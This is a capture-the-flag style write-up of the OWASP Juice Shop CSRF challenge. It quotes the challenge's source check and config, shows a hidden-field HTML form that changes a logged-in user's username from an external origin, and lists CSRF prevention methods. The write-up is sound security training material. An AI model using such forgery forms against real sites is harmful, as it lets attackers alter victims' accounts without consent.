# OWASP Juice Shop — CSRF

**Challenge:** CSRF  
**Difficulty:** ★★☆☆☆  
**Category:** Cross-Site Request Forgery  
**Date Completed:** 18 December 2026  
**Status:** Solved

---

## Goal of the Challenge

Change the username of a logged-in user via a Cross-Site Request Forgery attack from an external origin.

---

## Discovered Vulnerability

The profile update endpoint (`POST /profile`) accepts a username change without any CSRF token / anti-CSRF protection.  
The application only checks that the request comes from a specific allowed origin (configured in `overwriteUrlForCsrfChallenge`) and that the username actually changed.

### Challenge verification logic (from source)

```ts
challengeUtils.solveIf(challenges.csrfChallenge, () => {
  const url = config.get<string>('challenges.overwriteUrlForCsrfChallenge')
  return ((req.headers.origin?.includes('://' + url.replace(/^https?:\/\//, '')) ??
          (req.headers.referer?.includes('://' + url.replace(/^https?:\/\//, '')))) &&
          req.body.username !== user.username)
})
```

Default allowed origin in config:

```yaml
overwriteUrlForCsrfChallenge: 'http://html-edit.squarefree.com'
```

---

## Exploitation Steps

1. Log in to Juice Shop and open the User Profile page (`/#/profile`).
2. Create a simple HTML form on an allowed external origin (e.g. http://html-edit.squarefree.com):

```html
<form action="http://localhost:3000/profile" method="POST">
  <input type="hidden" name="username" value="csrf_test">
  <button type="submit">Submit</button>
</form>
```

3. While authenticated in Juice Shop (same browser), submit the form from the external page.
4. The request carries the session cookie → username is changed to `csrf_test`.
5. Challenge is solved automatically.

---

## Result of Exploitation

- Username successfully changed via CSRF from an external site.
- Challenge **CSRF** marked as solved.

---

## Screenshots

### Username changed to csrf_test

![Username changed](01-username-changed.png)

### CSRF form on external site

![CSRF form](02-csrf-form.png)

### Config – allowed origin

![Config](03-config-overwrite-url.png)

### updateUserProfile.ts – challenge check

![Source code](04-update-user-profile-source.png)

### Related routes source

![Routes](05-routes-source.png)

---

## Prevention Methods

1. Implement anti-CSRF tokens (synchronizer token pattern or double-submit cookie).
2. Validate Origin / Referer headers strictly (but do not rely on them alone).
3. Use SameSite cookie attribute (`Strict` or `Lax`).
4. Prefer state-changing operations via JSON APIs with custom headers (which trigger preflight).
5. Never trust that a request coming with a valid session cookie was intentionally initiated by the user.

---

## Key Takeaways

- Classic CSRF still works when state-changing endpoints lack proper protection.
- Juice Shop intentionally allows a specific external origin so the challenge can be solved safely in a lab environment.
- Always test authenticated state-changing actions from third-party origins.

---

## References

- [OWASP Juice Shop – CSRF](https://pwning.owasp-juice.shop/companion-guide/latest/part2/broken-access-control.html)
- [OWASP – Cross-Site Request Forgery](https://owasp.org/www-community/attacks/csrf)
- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
